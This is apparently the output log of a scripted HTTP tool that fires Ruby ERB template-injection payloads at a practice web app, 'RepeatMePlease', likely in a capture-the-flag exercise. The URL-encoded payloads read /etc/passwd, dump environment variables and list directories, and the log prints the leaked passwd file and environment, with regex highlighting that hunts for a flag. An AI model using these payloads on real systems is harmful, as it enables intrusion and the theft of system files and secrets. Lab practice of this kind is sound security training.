  42 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
  43 |                 <hr>
  44 |               
  45 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                           ^~~~~                                                                                                                                                                                                                                                                                                                                                                                   
  46 |                 <hr>
  47 |               
  48 |             </div>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  42 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
  43 |                 <hr>
  44 |               
  45 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                 ^~~~                                                                                                                                                                                                                                                                                                                                                                              
  46 |                 <hr>
  47 |               
  48 |             </div>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  42 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
  43 |                 <hr>
  44 |               
  45 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                                       ^~~~                                                                                                                                                                                                                                                                                                                                                        
  46 |                 <hr>
  47 |               
  48 |             </div>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  42 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
  43 |                 <hr>
  44 |               
  45 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                                                       ^~~~                                                                                                                                                                                                                                                                                                                                        
  46 |                 <hr>
  47 |               
  48 |             </div>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  42 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
  43 |                 <hr>
  44 |               
  45 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                                                                      ^~~~                                                                                                                                                                                                                                                                                                                         
  46 |                 <hr>
  47 |               
  48 |             </div>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  42 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
  43 |                 <hr>
  44 |               
  45 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                                                                                ^~~~                                                                                                                                                                                                                                                                                                               
  46 |                 <hr>
  47 |               
  48 |             </div>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  42 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
  43 |                 <hr>
  44 |               
  45 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                                                                                                                                                                                                                                                                        ^~~~                                                                                                                       
  46 |                 <hr>
  47 |               
  48 |             </div>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  42 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
  43 |                 <hr>
  44 |               
  45 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                                                                                                                                                                                                                                                                                                                                          ^~~~                                                     
  46 |                 <hr>
  47 |               
  48 |             </div>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  42 |                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
  43 |                 <hr>
  44 |               
  45 >                 <p>PATH|/usr/local/bundle/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin|HOSTNAME|09689d6fd2e9|LANG|C.UTF-8|RUBY_MAJOR|3.1|RUBY_VERSION|3.1.2|RUBY_DOWNLOAD_SHA256|ca10d017f8a1b6d247556622c841fc56b90c03b1803f87198da1e4fd3ec3bf2a|GEM_HOME|/usr/local/bundle|BUNDLE_SILENCE_ROOT_WARNING|1|BUNDLE_APP_CONFIG|/usr/local/bundle|FLAG||HOME|/root|RACK_ENV|development</p>
                                                                                                                                                                                                                                                                                                                                                                           ^~~~~                                   
  46 |                 <hr>
  47 |               
  48 |             </div>


--- Request #4 ---
Path: /generate?sentence=%3C%25%3D%20File.read(%27%2Fetc%2Fpasswd%27)%20%25%3E
Status: 200
Size: 3645 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Content-Length: 3645

<!doctype html>
<html lang="en">
  <head> 
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
 
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">

    <title>RepeatMePlease</title>
  </head>
  <body> 
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
      <a class="navbar-brand" href="#">RepeatMePlease</a>
      <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
      </button>
      <div class="collapse navbar-collapse" id="navbarNav">
        <ul class="navbar-nav ml-auto">
          <li class="nav-item">
            <a class="nav-link" href="/">Home</a>
          </li>
        </ul>
      </div>
    </nav>
 
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for 2 times
            </div>
            <div class="card-body">
              
                <p>root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
</p>
                <hr>
              
                <p>root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
</p>
                <hr>
              
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- Optional JavaScript -->
    <!-- jQuery first, then Popper.js, then Bootstrap JS -->
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.5.4/dist/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
  </body>
</html>


 


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  35 |         <div class="col-md-6 offset-md-3">
  36 |           <div class="card">
  37 |             <div class="card-header">
  38 >               Generated your sentence for 2 times
                      ^~~~~~~~~~                        
  39 |             </div>
  40 |             <div class="card-body">
  41 |               


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  39 |             </div>
  40 |             <div class="card-body">
  41 |               
  42 >                 <p>root:x:0:0:root:/root:/bin/bash
                           ^~~~~~                        
  43 | daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
  44 | bin:x:2:2:bin:/bin:/usr/sbin/nologin
  45 | sys:x:3:3:sys:/dev:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  39 |             </div>
  40 |             <div class="card-body">
  41 |               
  42 >                 <p>root:x:0:0:root:/root:/bin/bash
                                      ^~~~~~             
  43 | daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
  44 | bin:x:2:2:bin:/bin:/usr/sbin/nologin
  45 | sys:x:3:3:sys:/dev:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  39 |             </div>
  40 |             <div class="card-body">
  41 |               
  42 >                 <p>root:x:0:0:root:/root:/bin/bash
                                            ^~~~~~       
  43 | daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
  44 | bin:x:2:2:bin:/bin:/usr/sbin/nologin
  45 | sys:x:3:3:sys:/dev:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  40 |             <div class="card-body">
  41 |               
  42 |                 <p>root:x:0:0:root:/root:/bin/bash
  43 > daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
                             ^~~~                     
  44 | bin:x:2:2:bin:/bin:/usr/sbin/nologin
  45 | sys:x:3:3:sys:/dev:/usr/sbin/nologin
  46 | sync:x:4:65534:sync:/bin:/bin/sync


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  40 |             <div class="card-body">
  41 |               
  42 |                 <p>root:x:0:0:root:/root:/bin/bash
  43 > daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
                                       ^~~~           
  44 | bin:x:2:2:bin:/bin:/usr/sbin/nologin
  45 | sys:x:3:3:sys:/dev:/usr/sbin/nologin
  46 | sync:x:4:65534:sync:/bin:/bin/sync


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  41 |               
  42 |                 <p>root:x:0:0:root:/root:/bin/bash
  43 | daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
  44 > bin:x:2:2:bin:/bin:/usr/sbin/nologin
                            ^~~~           
  45 | sys:x:3:3:sys:/dev:/usr/sbin/nologin
  46 | sync:x:4:65534:sync:/bin:/bin/sync
  47 | games:x:5:60:games:/usr/games:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  42 |                 <p>root:x:0:0:root:/root:/bin/bash
  43 | daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
  44 | bin:x:2:2:bin:/bin:/usr/sbin/nologin
  45 > sys:x:3:3:sys:/dev:/usr/sbin/nologin
                            ^~~~           
  46 | sync:x:4:65534:sync:/bin:/bin/sync
  47 | games:x:5:60:games:/usr/games:/usr/sbin/nologin
  48 | man:x:6:12:man:/var/cache/man:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  44 | bin:x:2:2:bin:/bin:/usr/sbin/nologin
  45 | sys:x:3:3:sys:/dev:/usr/sbin/nologin
  46 | sync:x:4:65534:sync:/bin:/bin/sync
  47 > games:x:5:60:games:/usr/games:/usr/sbin/nologin
                            ^~~~                      
  48 | man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
  49 | lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
  50 | mail:x:8:8:mail:/var/mail:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  44 | bin:x:2:2:bin:/bin:/usr/sbin/nologin
  45 | sys:x:3:3:sys:/dev:/usr/sbin/nologin
  46 | sync:x:4:65534:sync:/bin:/bin/sync
  47 > games:x:5:60:games:/usr/games:/usr/sbin/nologin
                                       ^~~~           
  48 | man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
  49 | lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
  50 | mail:x:8:8:mail:/var/mail:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  45 | sys:x:3:3:sys:/dev:/usr/sbin/nologin
  46 | sync:x:4:65534:sync:/bin:/bin/sync
  47 | games:x:5:60:games:/usr/games:/usr/sbin/nologin
  48 > man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
                                       ^~~~           
  49 | lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
  50 | mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
  51 | news:x:9:9:news:/var/spool/news:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  46 | sync:x:4:65534:sync:/bin:/bin/sync
  47 | games:x:5:60:games:/usr/games:/usr/sbin/nologin
  48 | man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
  49 > lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
                                    ^~~~           
  50 | mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
  51 | news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
  52 | uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  47 | games:x:5:60:games:/usr/games:/usr/sbin/nologin
  48 | man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
  49 | lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
  50 > mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
                                   ^~~~           
  51 | news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
  52 | uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
  53 | proxy:x:13:13:proxy:/bin:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  48 | man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
  49 | lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
  50 | mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
  51 > news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
                                         ^~~~           
  52 | uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
  53 | proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
  54 | www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  49 | lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
  50 | mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
  51 | news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
  52 > uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
                                           ^~~~           
  53 | proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
  54 | www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
  55 | backup:x:34:34:backup:/var/backups:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  50 | mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
  51 | news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
  52 | uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
  53 > proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
                                  ^~~~           
  54 | www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
  55 | backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
  56 | list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  51 | news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
  52 | uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
  53 | proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
  54 > www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
                                            ^~~~           
  55 | backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
  56 | list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
  57 | irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  52 | uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
  53 | proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
  54 | www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
  55 > backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
                                            ^~~~           
  56 | list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
  57 | irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
  58 | gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  53 | proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
  54 | www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
  55 | backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
  56 > list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
                                                     ^~~~           
  57 | irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
  58 | gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
  59 | nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  54 | www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
  55 | backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
  56 | list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
  57 > irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
                                    ^~~~           
  58 | gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
  59 | nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
  60 | _apt:x:100:65534::/nonexistent:/usr/sbin/nologin


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  55 | backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
  56 | list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
  57 | irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
  58 > gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
                                                                         ^~~~           
  59 | nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
  60 | _apt:x:100:65534::/nonexistent:/usr/sbin/nologin
  61 | </p>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  56 | list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
  57 | irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
  58 | gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
  59 > nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
                                                  ^~~~           
  60 | _apt:x:100:65534::/nonexistent:/usr/sbin/nologin
  61 | </p>
  62 |                 <hr>


Regexp Match [(flag|FLAG|49|error|Error|root:|Generated|usr|PATH)]:
  57 | irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
  58 | gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
  59 | nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
  60 > _apt:x:100:65534::/nonexistent:/usr/sbin/nologin
                                        ^~~~          
... (output truncated at 50000 bytes, see full results in saved file)
[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /generate?sentence=%3C%25%3D%20Dir.entries(%2...   200      1905      
[info] 1      /generate?sentence=%3C%25%3D%20Dir.pwd%20%25%3E    200      1809      
[info] 3      /generate?sentence=%3C%25%3D%20ENV.to_a.join(...   200      2547      
[info] 4      /generate?sentence=%3C%25%3D%20File.read(%27%...   200      3645      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
